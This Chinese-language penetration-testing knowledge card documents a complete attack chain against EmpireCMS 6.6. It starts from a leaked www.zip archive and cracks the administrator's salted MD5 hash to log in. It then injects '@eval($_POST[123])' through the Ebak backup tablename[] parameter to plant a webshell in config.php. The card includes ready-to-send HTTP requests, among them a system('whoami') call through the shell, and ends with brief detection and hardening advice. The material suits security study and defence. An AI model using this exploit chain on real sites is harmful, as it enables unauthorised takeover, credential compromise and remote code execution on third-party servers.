---
id: web-php-rce-empirecms-source-leak-enewsuser-ebak-getshell
title: EmpireCMS 源码泄露到 getshell：从 phome_enewsuser 提取管理员 MD5+盐登录后台，再用内置 Ebak 备份 tablename 注入写 config.php
type: scenario
domain: web
path: web/php/rce
technique: empirecms-source-leak-admin-ebak-chain
aliases:
- 源码泄露到getshell(2)
- EmpireCMS 6.6 源码泄露
- phome_enewsuser 管理员哈希
- 帝国CMS 后台 getshell
- /e/admin/ebak/phome.php
- tablename @eval 写马
- Ebak_DoEbak 备份注入
tags:
- php
- empirecms
- source-leak
- credential-leak
- admin
- ebak
- backup
- config-injection
- webshell
- pentest
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
affected_versions: EmpireCMS 7.5 及之前版本（原文漏洞描述；目标为 6.6）
verification:
  verified_by: verifier-V852
  verified_at: '2026-11-16T08:23:36+08:00'
  notes: 已对照原文与28图核对：robots.txt EmpireCMS、phome_enewsuser旧备份凭据md5(md5(pass)+salt)->kite、后台6.6（图01-06）、Ebak_DoEbak 无引号拼接与WriteFiletext_n chmod0777、tablename[]=@eval([123])请求与备份目录回显、webshell连接（图07-24）。目标disable_functions/open_basedir见图15，卡内描述属实；版本'7.5及之前'与原文漏洞4描述一致，目标6.6已在卡内注明。SQL outfile路线按图25-28实为Access denied，卡片skipped理由成立。dedup最高为同sink的empirebak卡(0.261)但payload与链不同，保留。
---

## 一句话结论

站点根目录泄露 `www.zip` 源码后，攻击者不需要找到明文口令：按开源 CMS 的表结构定位管理员表 `phome_enewsuser`，从源码/备份中取出管理员用户名、MD5 哈希与盐值，破解后登录 `/e/admin/`（本例 6.6），再在后台「备份与恢复数据-备份数据」的 `tablename[]` 参数里注入 `@eval($_POST[123])`，借 `Ebak_DoEbak` 把代码拼进备份目录的 `config.php`，访问 `/e/admin/ebak/bdata/<备份目录>/config.php` 即得到可连接的 WebShell。

## 原理

- **源码包泄露与表结构定位**：Web 根目录的 `www.zip` 可直接下载；`robots.txt` 暴露 CMS 为 EmpireCMS（开源），于是可以按公开的数据表结构在泄露源码/备份中搜索管理员表 `phome_enewsuser`——本例命中源码自带的旧备份配置 `e/admin/ebak/bdata/shland_20130528212625/config.php`，其中 `replace into 'phome_enewsuser' values(...)` 记录了管理员用户名、MD5 哈希与盐值，按 `md5(md5($pass).$salt)` 离线破解得到后台口令 `kite`，登录 `/e/admin/`，从登录页确认版本（6.6）。
- **开源 CMS 的利用思路**：拿到后台后先按版本复现公开历史漏洞；本例二开删掉了部分表（模板分组表、模型相关表不存在），模板/模型导入类 getshell 失效，最终落在「备份与恢复-备份数据」功能。
- **Ebak 备份写文件 sink**：`e/admin/ebak/class/functions.php` 的 `Ebak_DoEbak($add)` 把 `$add`（即 `$_POST`）中的字段拼成一段 PHP 配置字符串，再 `WriteFiletext_n` 写入 `$bakpath/<mypath>/config.php`（写入后还会 `@chmod($filepath, 0777)`）。其中 `tablename` 数组被循环拼成两个变量：`$b_table` 是逗号拼接的表名字符串、被双引号包裹；而 `$d_table` 按 `\$tb[".$tablename[$i]."]=0;\r\n` 生成，**整体不加引号**地作为 PHP 语句写进 config.php。
- **为什么是 tablename**：config.php 中每行是 `$tb[<tablename元素>]=0;`——数组下标位置会被 PHP 求值。提交 `tablename[]=@eval($_POST[123])` 后生成 `$tb[@eval($_POST[123])]=0;`，访问 config.php 时下标表达式 `@eval($_POST[123])` 先执行，即任意 PHP 代码执行。同一拼接模板里其他参数要么被双引号包裹（`mydbname` 等），要么被强制转 int（`baktype`/`filesize`/`bakline`/`autoauf`/`bakstru` 等，传字符串会变成 0），只有 `tablename` 能注入可执行表达式。
- **写入位置与访问**：备份请求里的 `mypath` 决定备份目录名（响应会回显备份文件夹名），config.php 固定落在 `e/admin/ebak/bdata/<mypath>/`，该目录默认在 Web 可访问路径下，访问并 POST `123=<代码>` 即可执行任意 PHP（原文成功 getshell）。
- 同组件的源码级细节与独立 EmpireBak 版本的另一 payload 形态见关联卡；本卡聚焦「源码泄露 → 管理员凭据 → 后台备份注入」的完整实战链。

## 触发条件

- Web 根目录或子目录存在可下载的源码压缩包（本例 `www.zip`），且其中包含可定位管理员凭据的文件（源码、SQL 备份、配置文件）。
- 管理员口令哈希可被离线破解（本例 MD5+盐，明文为常见弱口令）。
- 后台地址未改（默认 `/e/admin/`），登录后当前账号有「备份与恢复数据」权限。
- 备份目录 `e/admin/ebak/bdata/` 可写且可被 HTTP 访问（默认部署条件）。

## 利用步骤

1. **拿源码**：访问 `http://target/www.zip` 下载源码；`robots.txt` 等指纹确认 CMS 与版本线，查公开数据表结构。
2. **找管理员凭据**：在源码中全局搜索 `phome_enewsuser`，定位保存管理员记录的文件/备份，取出用户名、`password` 哈希与盐值。
3. **破解并登录**：离线破解 MD5（加盐）得到口令，访问 `/e/admin/` 登录，从登录页/后台确认版本（本例 6.6）。
4. **筛选可用历史漏洞**：按版本复现公开 getshell；模板、模型相关表被删则跳过，保留「备份与恢复数据」路线。
5. **备份注入**：抓「备份数据」请求，把 `tablename[]` 改为 `@eval($_POST[123])` 提交；响应给出备份文件夹名（如 `hdm1010482_db_20211229152350`）。
6. **连接 WebShell**：访问 `/e/admin/ebak/bdata/<备份文件夹>/config.php`，POST `123=<PHP 代码>` 执行（原文成功连上 WebShell；该目标 `disable_functions` 禁用了 `system`/`exec` 等命令函数且 `open_basedir` 受限，客户端以 bypass 模式连接，可执行 PHP 代码并读取站点真实路径，后续再借真实路径做数据库/文件操作）。

## PoC

登录后台后的备份注入请求（原文抓包，Cookie 已省略）：

```http
POST /e/admin/ebak/phome.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

phome=DoEbak&mydbname=<数据库名>&baktype=phpinfo()&filesize=300&bakline=500&autoauf=1&bakstru=1&dbchar=gbk&bakdatatype=1&mypath=<备份目录名>&insertf=replace&waitbaktime=0&readme=&autofield=&tablename%5B%5D=@eval($_POST[123])&chkall=on&Submit=开始备份
```

生成的备份配置文件（`/e/admin/ebak/bdata/<备份目录名>/config.php`）中出现一行 `$tb[@eval($_POST[123])]=0;`；访问并 POST：

```http
POST /e/admin/ebak/bdata/<备份目录名>/config.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

123=system('whoami');
```

## 变体与关联

- [[web-php-rce-empirebak-backup-tablename-config-injection]]：同一 `Ebak_DoEbak` sink 的源码级分析与独立 EmpireBak v5.1 的另一种 payload（`tablename[]=1]=1;eval($_POST[0]);//`，闭合 `$tb[...]` 赋值）；本卡是 EmpireCMS 内置 Ebak 的实战链与 `$d_table` 直接注入形态。
- [[web-generic-file-upload-empirecms-model-import-mod-php-rce]]：EmpireCMS 后台「导入系统模型」getshell；本例因模型表被删不可用，属同 CMS 其它后台入口。
- [[pentest-initial-access-web-backup-zip-weak-password-cms-credential]]：另一种源码/备份包泄露取凭据的入口（加密 zip 弱口令），本卡是未加密源码包 + 管理员表哈希。
- 变体：`mypath` 可控制写入的备份目录；凭据也可能来自 SQL 备份、`.env`、`config.php.bak` 等；后台地址若被改动需按目录扫描结果调整。
- 边界：源码包不含管理员记录/哈希不可破解时链条中断；管理员无备份权限或 `bdata` 目录禁止访问时写马不可达；二开删表会让部分历史漏洞失效，需要按实际表结构筛选。

## 检测与防御

- 检测：Web 根目录出现 `www.zip` 等源码/备份包（文件监控与目录扫描）；后台备份请求 `tablename[]` 含 `@eval`、`$_POST`、分号等代码特征；`e/admin/ebak/bdata/*/config.php` 被外部访问或内容出现非常规 PHP；后台登录异常来源与弱口令爆破。
- 修复/加固：删除 Web 目录下源码与备份包，`.zip` 等禁止直接下载；管理员口令使用强哈希（password_hash）并强口令；升级 EmpireCMS 或移除不用的备份模块；`bdata` 目录禁止 HTTP 访问与脚本执行；后台限制来源 IP/加二次认证。
